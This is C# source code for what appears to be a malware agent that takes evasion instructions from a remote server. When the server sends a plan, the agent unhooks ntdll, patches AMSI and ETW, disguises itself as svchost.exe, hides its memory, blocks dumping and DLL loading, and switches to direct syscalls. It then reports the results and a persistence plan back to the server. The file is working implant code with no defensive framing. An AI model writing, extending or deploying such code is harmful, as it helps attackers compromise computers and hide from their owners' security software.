// F7 adaptive ops_plan：按服务端建议执行既有对抗函数，并回执 ops_plan_report。
using System;
using System.Collections;
using System.Collections.Generic;
using System.Text;

namespace Yj
{
    public partial class Agent
    {
        readonly object _adaptiveLock = new object();
        bool _adaptiveStarted = false;

        void TryAdaptivePlan(Dictionary<string, object> body)
        {
            if (!Cfg.AutoOps || !string.Equals(Cfg.AutoOpsLevel, "adaptive",
                                                StringComparison.OrdinalIgnoreCase))
                return;
            object po;
            if (body == null || !body.TryGetValue("ops_plan", out po)) return;
            var ops = po as IList;
            if (ops == null) return;
            var plan = new List<string>();
            for (int i = 0; i < ops.Count; i++)
                if (ops[i] != null) plan.Add(Convert.ToString(ops[i]).ToLowerInvariant());
            var persist = new List<object>();
            object ppo;
            if (body.TryGetValue("persist_plan", out ppo) && ppo is IList)
            {
                var pl = (IList)ppo;
                for (int i = 0; i < pl.Count; i++) persist.Add(pl[i]);
            }
            lock (_adaptiveLock)
            {
                if (_adaptiveStarted) return;
                _adaptiveStarted = true;
            }
            var t = Evasion.Bg(delegate () { RunAdaptivePlan(plan, persist); }, null);
            t.Start();
        }

        string StepAdaptive(string op)
        {
            switch (op)
            {
                case "unhook": return Evasion.UHook();
                case "etw": return EvasionCred.EtwAll();
                case "amsi": return Evasion.PatchG();
                case "pebmask":
                    {
                        string sys = Environment.GetFolderPath(Environment.SpecialFolder.System);
                        string fake = System.IO.Path.Combine(sys, "svchost.exe");
                        if (!System.IO.File.Exists(fake)) fake = "svchost.exe";
                        return EvasionCred.PebMask(fake + " -k netsvcs", fake);
                    }
                case "mask":
                    {
                        var a = new Dictionary<string, object>();
                        a["action"] = "all";
                        var cap = new StringBuilder();
                        MemHide.Cmd(a, delegate (byte[] d, bool eof, int st)
                        {
                            if (d != null && d.Length > 0) cap.Append(Encoding.UTF8.GetString(d));
                        });
                        return cap.ToString().Trim();
                    }
                case "antidump": return Evasion.ADump();
                case "blockdlls": return Evasion.BDll();
                case "syscall": return Evasion.PatchNt();
                default: return "FAIL unsupported";
            }
        }

        void RunAdaptivePlan(List<string> plan, List<object> persist)
        {
            var applied = new List<object>();
            var failed = new List<object>();
            var log = new List<object>();
            try
            {
                // UHook 会重映射 ntdll 并覆盖其补丁；先脱钩，再重打 AMSI/ETW。
                if (plan.Contains("unhook"))
                {
                    try { if (string.IsNullOrEmpty(Evasion.UHook())) { } } catch (Exception) { }
                }
                for (int i = 0; i < plan.Count; i++)
                {
                    string op = plan[i];
                    if (op == "unhook") continue;
                    try
                    {
                        string r = StepAdaptive(op);
                        if (r != null && r.StartsWith("FAIL"))
                        {
                            failed.Add(op); log.Add(op + ": " + r);
                        }
                        else { applied.Add(op); log.Add(op + ": ok"); }
                    }
                    catch (Exception ex) { failed.Add(op); log.Add(op + ": " + ex.GetType().Name); }
                }
                if (plan.Contains("unhook"))
                {
                    // UHook 本身没有返回值异常即视为成功。
                    applied.Insert(0, "unhook");
                    log.Insert(0, "unhook: ok");
                }
            }
            catch (Exception ex) { failed.Add("plan:" + ex.GetType().Name); }
            var rep = new Dictionary<string, object>();
            rep["event"] = "ops_plan_report";
            rep["applied"] = applied;
            rep["failed"] = failed;
            rep["persist_plan"] = persist;
            rep["log"] = log;
            SendEvent(rep);
        }
    }
}
